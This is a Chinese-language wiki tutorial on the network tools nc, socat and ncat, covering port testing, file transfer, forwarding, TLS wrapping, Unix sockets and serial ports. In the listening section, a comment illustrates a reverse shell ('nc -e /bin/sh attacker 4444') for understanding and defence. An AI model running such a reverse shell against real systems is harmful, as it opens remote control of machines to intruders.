-----

| Title     | Network Nc Socat                                     |
| --------- | ---------------------------------------------------- |
| Created @ | `2026-12-01T14:36:37Z`                               |
| Updated @ | `2026-12-01T14:36:37Z`                               |
| Labels    | \`\`                                                 |
| Edit @    | [here](https://github.com/junxnone/xwiki/issues/657) |

-----

# nc 与 socat

`nc`（netcat）被称为网络的"瑞士军刀"：能读写 TCP / UDP
连接，用来**测试端口、临时传文件、调试协议、做简易服务**。`socat`
是它的增强版，能在**两个任意数据通道之间中转**（socket、文件、管道、串口、SSL、PTY、子进程），功能强得多。

## nc 基础

不同系统有不同实现（OpenBSD nc、GNU netcat、ncat（nmap 项目）、busybox nc），参数略有差别。以下以
OpenBSD nc / ncat 为准。

``` bash
nc -zv 10.0.0.5 22                    # -z 只扫描不传数据，-v 详细：测试 TCP 端口是否开放
nc -zv 10.0.0.5 20-100                # 端口范围
nc -zvu 10.0.0.5 53                   # -u UDP（UDP 无连接，结果不一定可靠）
nc -w 3 -zv host 443                  # -w 3 秒超时
nc host 80                            # 连上去手动输入请求
printf 'GET / HTTP/1.0\r\nHost: example.com\r\n\r\n' | nc example.com 80
```

### 监听与传文件

``` bash
# 接收端
nc -l 9000 > received.bin             # 监听 9000，写入文件（某些版本写作 nc -l -p 9000）
# 发送端
nc 10.0.0.5 9000 < send.bin
# 传目录：tar 打包 + 管道
tar czf - dir/ | nc 10.0.0.5 9000                       # 发送
nc -l 9000 | tar xzf -                                   # 接收
# 校验
sha256sum send.bin received.bin
```

### 简易聊天与端口转发

``` bash
nc -l 9000                           # A 端
nc A_ip 9000                         # B 端，双方键盘输入互发
# 简易单次 HTTP 服务
printf 'HTTP/1.1 200 OK\r\nContent-Length: 5\r\n\r\nhello' | nc -l 8080
# 反向 Shell 的原理（仅用于理解与授权测试，防御者应知道它的特征）
#   受害者： nc -e /bin/sh attacker 4444
#   防御：出站默认拒绝、监控异常出站连接
```

nc 的优势是**零安装、行为透明**，缺点是没有加密、没有重连、不支持复杂中转。需要加密时配合 `openssl s_client` /
`socat` / `ncat --ssl`。

## socat：任意通道之间的中转

基本形式：`socat [选项] 地址1 地址2`，数据在两者之间**双向**流动。

``` text
socat <地址1> <地址2>
地址类型：TCP:host:port  TCP-LISTEN:port  UDP:host:port  UDP-LISTEN:port
          OPENSSL:host:port  OPENSSL-LISTEN:port  UNIX-CONNECT:path  UNIX-LISTEN:path
          FILE:path  STDIO(-)  EXEC:cmd  SYSTEM:cmd  PIPE  PTY  /dev/ttyUSB0  ...
```

### 端口转发与代理

``` bash
# TCP 端口转发：本机 8080 → 10.0.0.5:80
socat TCP-LISTEN:8080,fork,reuseaddr TCP:10.0.0.5:80
# fork：每个连接创建子进程，使可同时处理多个；reuseaddr：避免 TIME_WAIT 占用
# UDP 转发
socat UDP-LISTEN:5353,fork UDP:8.8.8.8:53
# 通过 HTTP 代理连接目标（CONNECT）
socat - PROXY:proxy.example.com:target.example.com:443,proxyport=8080
# 通过 SOCKS4A / SOCKS5（配合 tor 等）
socat TCP-LISTEN:2222,fork SOCKS4A:127.0.0.1:target:22,socksport=9050
```

### TLS（简易 openssl）

``` bash
# TLS 客户端连接并交互（像 openssl s_client，但更方便）
socat - OPENSSL:example.com:443,verify=1
# 简易 TLS 服务端（需要证书）
openssl req -x509 -newkey rsa:2048 -nodes -keyout k.pem -out c.pem -days 365 -subj /CN=localhost
cat k.pem c.pem > s.pem
socat OPENSSL-LISTEN:4443,cert=s.pem,verify=0,fork SYSTEM:'echo hello'
# 把明文服务包成 TLS 服务
socat OPENSSL-LISTEN:8443,cert=s.pem,verify=0,fork TCP:127.0.0.1:8080
```

### Unix 套接字与文件、串口

``` bash
# 用 curl / nc 访问 Unix 套接字服务（Docker API）
curl --unix-socket /var/run/docker.sock http://localhost/containers/json
socat - UNIX-CONNECT:/var/run/docker.sock
# 把 Unix 套接字暴露成 TCP（谨慎：会暴露 root 级 API，仅限本机或加认证）
socat TCP-LISTEN:2375,bind=127.0.0.1,fork UNIX-CONNECT:/var/run/docker.sock
# 串口调试
socat -,raw,echo=0 /dev/ttyUSB0,b115200,raw,echo=0
# 把串口共享到网络
socat TCP-LISTEN:5000,reuseaddr,fork /dev/ttyUSB0,b115200,raw,echo=0
# 创建一对虚拟串口
socat -d -d PTY,raw,echo=0 PTY,raw,echo=0
```

### 调试与网络测试

``` bash
socat -v TCP-LISTEN:8080,fork TCP:backend:80           # -v 把中转的数据打印到标准错误，当简易抓包代理
socat -x - TCP:example.com:80                           # -x 十六进制转储
# 简易 echo / 回显服务器
socat TCP-LISTEN:7000,fork EXEC:cat
# 测试广播 / 组播
socat UDP4-DATAGRAM:255.255.255.255:9999,broadcast -
socat UDP4-RECVFROM:5007,ip-add-membership=239.1.1.1:eth0,fork -
# 与 VSOCK / SCTP
socat - SCTP:10.0.0.5:9000
```

## ncat（nmap 提供）

``` bash
ncat -lvk 9000                          # -k 允许多个连接，保持监听
ncat --ssl -l 9443 --ssl-cert c.pem --ssl-key k.pem
ncat --ssl example.com 443
ncat -l 8080 --allow 10.0.0.0/24 --keep-open --broker       # 简易聊天室
ncat --proxy proxy:8080 --proxy-type http target 22
```

## 对比

| 工具                | 优点                                                                               | 局限                                                                                      |
| ----------------- | -------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------- |
| nc                | 简单、到处都有                                                                          | 无加密、功能少，各版本参数不统一                                                                        |
| ncat              | 支持 SSL、ACL、代理、多连接                                                                | 需安装 nmap 包                                                                              |
| **socat**         | 通道类型极多、双向中转、fork、TLS、EXEC                                                        | 语法复杂，选项多                                                                                |
| openssl s\_client | 调试 TLS 细节、证书                                                                     | 主要用于 TLS，见 [数字证书与 PKI](https://junxnone.github.io/xwiki/#/0641_Network_Certificate_PKI) |
| curl              | 应用层协议，见 [curl 与 wget](https://junxnone.github.io/xwiki/#/0656_Network_Curl_Wget) | 不适合原始 TCP                                                                               |

表中三列：工具、优点、局限。

## 安全提示

  - `socat`/`nc` 暴露的端口无认证，**不要在公网长期运行**；绑定 `bind=127.0.0.1` 并配合防火墙；
  - 将 Docker socket 等高权限接口暴露到网络等同于交出 root；
  - `nc -e` / `EXEC:` / `SYSTEM:`
    可远程执行命令，仅在隔离环境测试，并留意它们常被攻击者利用——**监控异常的出站连接**（见
    [抓包分析可疑流量](https://junxnone.github.io/xwiki/#/0651_Network_Suspicious_Traffic)）；
  - 传文件后校验哈希；敏感数据使用 TLS 或 SSH（`scp`/`rsync`）。

## 常见问题

1.  **`nc -l -p` 与 `nc -l` 不一样**：不同实现语法不同，先看 `nc -h`；
2.  **UDP 测试"成功"但实际不通**：UDP 无握手，`-z` 的结果不可靠，需要双方实际收发；
3.  **连接立刻关闭**：对端关闭写端，nc 默认 EOF 就退出，可用 `-q` / `-N`（版本不同）控制；
4.  **socat 转发只服务一个连接**：忘了 `fork`；
5.  **端口被占用**：`ss -ltnp | grep :8080`，见
    [端口与套接字地址](https://junxnone.github.io/xwiki/#/0607_Network_Port_Socket_Address)。

## 所属系列

本文属于 xwiki [网络
RoadMap](https://junxnone.github.io/xwiki/#/0569_Network_RoadMap) 的「7
Linux 网络工具」章节。

## 相关文章

  - [curl 与
    wget](https://junxnone.github.io/xwiki/#/0656_Network_Curl_Wget)
  - [SSH
    隧道与端口转发](https://junxnone.github.io/xwiki/#/0675_Network_SSH_Tunnel)
  - [TCP
    客户端与服务端示例](https://junxnone.github.io/xwiki/#/0679_Network_Socket_TCP_Example)

## Reference

  - [socat(1) - Linux manual page](https://linux.die.net/man/1/socat)
  - [Ncat Reference Guide](https://nmap.org/ncat/guide/)
  - [nc(1) - OpenBSD manual](https://man.openbsd.org/nc.1)
